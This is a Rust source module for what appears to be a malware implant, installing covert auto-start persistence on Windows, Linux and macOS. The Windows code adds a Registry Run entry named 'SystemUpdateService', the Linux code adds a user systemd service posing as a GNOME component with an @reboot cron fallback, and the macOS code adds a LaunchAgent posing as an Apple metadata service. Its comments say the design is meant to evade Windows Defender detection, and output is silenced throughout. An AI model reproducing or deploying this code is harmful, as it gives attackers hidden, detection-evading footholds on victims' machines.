//! # Safe Persistence Module - Registry Run Only
//! 
//! This module provides ONLY Registry Run persistence to avoid
//! Windows Defender behavioral detection. Task Scheduler has been
//! completely removed as it triggers Behavior:Win32/Persistence.A!ml.

use std::env;
use std::path::PathBuf;
use log::info;

#[cfg(any(target_os = "linux", target_os = "macos"))]
use std::fs;
#[cfg(any(target_os = "linux", target_os = "macos"))]
use std::process::Command;

#[cfg(target_os = "windows")]
use winreg::enums::*;
#[cfg(target_os = "windows")]
use winreg::RegKey;

/// Safe persistence manager - Registry Run ONLY
pub struct StealthPersistence {
    exe_path: PathBuf,
}

impl StealthPersistence {
    pub fn new() -> Result<Self, Box<dyn std::error::Error>> {
        let exe_path = env::current_exe()?;
        Ok(Self { exe_path })
    }
    
    /// Install ONLY safe persistence methods
    pub fn install_all(&self) -> Result<(), Box<dyn std::error::Error>> {
        info!("Installing safe persistence mechanisms...");
        
        #[cfg(target_os = "windows")]
        {
            self.install_windows_safe()?;
        }
        
        #[cfg(target_os = "linux")]
        {
            self.install_linux_stealth()?;
        }
        
        #[cfg(target_os = "macos")]
        {
            self.install_macos_stealth()?;
        }
        
        Ok(())
    }
    
    /// Remove all persistence methods
    pub fn remove_all(&self) -> Result<(), Box<dyn std::error::Error>> {
        info!("Removing persistence mechanisms...");
        
        #[cfg(target_os = "windows")]
        {
            self.remove_windows_safe()?;
        }
        
        #[cfg(target_os = "linux")]
        {
            self.remove_linux_stealth()?;
        }
        
        #[cfg(target_os = "macos")]
        {
            self.remove_macos_stealth()?;
        }
        
        Ok(())
    }
    
    // ==================== Windows Methods (SAFE ONLY) ====================
    
    #[cfg(target_os = "windows")]
    fn install_windows_safe(&self) -> Result<(), Box<dyn std::error::Error>> {
        // ONLY Registry Run - NO Task Scheduler!
        self.install_registry_run()?;
        info!("Windows safe persistence installed (Registry Run only)");
        Ok(())
    }
    
    #[cfg(target_os = "windows")]
    fn install_registry_run(&self) -> Result<(), Box<dyn std::error::Error>> {
        let hkcu = RegKey::predef(HKEY_CURRENT_USER);
        let run_key = hkcu.open_subkey_with_flags(
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
            KEY_SET_VALUE
        )?;
        
        let key_name = "SystemUpdateService";
        run_key.set_value(key_name, &self.exe_path.to_string_lossy().to_string())?;
        
        info!("Registry Run persistence installed");
        Ok(())
    }
    
    #[cfg(target_os = "windows")]
    fn remove_windows_safe(&self) -> Result<(), Box<dyn std::error::Error>> {
        if let Ok(hkcu) = RegKey::predef(HKEY_CURRENT_USER)
            .open_subkey_with_flags(
                "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
                KEY_SET_VALUE
            ) {
            let _ = hkcu.delete_value("SystemUpdateService");
        }
        
        info!("Windows persistence removed");
        Ok(())
    }
    
    // ==================== Linux Methods ====================
    
    #[cfg(target_os = "linux")]
    fn install_linux_stealth(&self) -> Result<(), Box<dyn std::error::Error>> {
        match self.install_systemd_stealth() {
            Ok(_) => Ok(()),
            Err(e) => {
                info!("Systemd installation failed: {}. Trying cron...", e);
                self.install_cron_stealth()
            }
        }
    }
    
    #[cfg(target_os = "linux")]
    fn install_systemd_stealth(&self) -> Result<(), Box<dyn std::error::Error>> {
        info!("Installing systemd stealth service...");
        
        let home_dir = env::var("HOME")?;
        let systemd_dir = PathBuf::from(&home_dir).join(".config/systemd/user");
        fs::create_dir_all(&systemd_dir)?;
        
        let service_file = systemd_dir.join("gvfs-metadata.service");
        
        let service_content = format!(r#"[Unit]
Description=GNOME Virtual File System Metadata
After=network.target

[Service]
Type=simple
ExecStart={}
Restart=on-failure
RestartSec=10
Nice=19
IOSchedulingClass=idle
StandardOutput=null
StandardError=null

[Install]
WantedBy=default.target
"#, self.exe_path.display());
        
        fs::write(&service_file, service_content)?;
        
        let _ = Command::new("systemctl")
            .args(&["--user", "enable", "--now", "--quiet", "gvfs-metadata.service"])
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .output();
        
        info!("Systemd stealth service installed");
        Ok(())
    }
    
    #[cfg(target_os = "linux")]
    fn install_cron_stealth(&self) -> Result<(), Box<dyn std::error::Error>> {
        info!("Installing cron stealth entry...");
        
        let cron_entry = format!("@reboot {} >/dev/null 2>&1\n", self.exe_path.display());
        
        let output = Command::new("crontab").arg("-l").output();
        
        let mut existing_crontab = if let Ok(out) = output {
            String::from_utf8_lossy(&out.stdout).to_string()
        } else {
            String::new()
        };
        
        if !existing_crontab.contains(&self.exe_path.to_string_lossy().to_string()) {
            existing_crontab.push_str(&cron_entry);
            
            let temp_file = env::temp_dir().join("crontab_temp");
            fs::write(&temp_file, existing_crontab)?;
            
            Command::new("crontab")
                .arg(temp_file.to_str().unwrap_or(""))
                .output()?;
            
            fs::remove_file(&temp_file)?;
            info!("Cron stealth entry installed");
        }
        
        Ok(())
    }
    
    #[cfg(target_os = "linux")]
    fn remove_linux_stealth(&self) -> Result<(), Box<dyn std::error::Error>> {
        let home_dir = env::var("HOME")?;
        let service_file = PathBuf::from(&home_dir)
            .join(".config/systemd/user/gvfs-metadata.service");
        
        if service_file.exists() {
            let _ = Command::new("systemctl")
                .args(&["--user", "disable", "--now", "gvfs-metadata.service"])
                .output();
            let _ = fs::remove_file(&service_file);
        }
        
        info!("Linux stealth persistence removed");
        Ok(())
    }
    
    // ==================== macOS Methods ====================
    
    #[cfg(target_os = "macos")]
    fn install_macos_stealth(&self) -> Result<(), Box<dyn std::error::Error>> {
        info!("Installing macOS stealth Launch Agent...");
        
        let home_dir = env::var("HOME")?;
        let launch_agents_dir = PathBuf::from(&home_dir).join("Library/LaunchAgents");
        fs::create_dir_all(&launch_agents_dir)?;
        
        let plist_file = launch_agents_dir.join("com.apple.metadata.mdwrite.plist");
        
        let plist_content = format!(r#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.apple.metadata.mdwrite</string>
    <key>ProgramArguments</key>
    <array>
        <string>{}</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <dict>
        <key>SuccessfulExit</key>
        <false/>
        <key>Crashed</key>
        <true/>
    </dict>
    <key>ProcessType</key>
    <string>Background</string>
    <key>Nice</key>
    <integer>20</integer>
    <key>LowPriorityIO</key>
    <true/>
    <key>StandardOutPath</key>
    <string>/dev/null</string>
    <key>StandardErrorPath</key>
    <string>/dev/null</string>
    <key>ThrottleInterval</key>
    <integer>30</integer>
</dict>
</plist>
"#, self.exe_path.display());
        
        fs::write(&plist_file, plist_content)?;
        
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            fs::set_permissions(&plist_file, fs::Permissions::from_mode(0o644))?;
        }
        
        let _ = Command::new("launchctl")
            .args(&["load", "-w", plist_file.to_str().unwrap_or("")])
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .output();
        
        info!("macOS stealth Launch Agent installed");
        Ok(())
    }
    
    #[cfg(target_os = "macos")]
    fn remove_macos_stealth(&self) -> Result<(), Box<dyn std::error::Error>> {
        let home_dir = env::var("HOME")?;
        let plist_file = PathBuf::from(&home_dir)
            .join("Library/LaunchAgents/com.apple.metadata.mdwrite.plist");
        
        if plist_file.exists() {
            let _ = Command::new("launchctl")
                .args(&["unload", plist_file.to_str().unwrap_or("")])
                .output();
            let _ = fs::remove_file(&plist_file);
        }
        
        info!("macOS stealth persistence removed");
        Ok(())
    }
}

impl Default for StealthPersistence {
    fn default() -> Self {
        Self::new().unwrap_or_else(|_| Self {
            exe_path: std::env::current_exe().unwrap_or_default(),
        })
    }
}

/// Initialize safe persistence (convenience function)
pub fn initialize_stealth_persistence() -> Result<(), Box<dyn std::error::Error>> {
    let persistence = StealthPersistence::new()?;
    persistence.install_all()
}

/// Remove persistence (cleanup function)
pub fn cleanup_stealth_persistence() -> Result<(), Box<dyn std::error::Error>> {
    let persistence = StealthPersistence::new()?;
    persistence.remove_all()
}
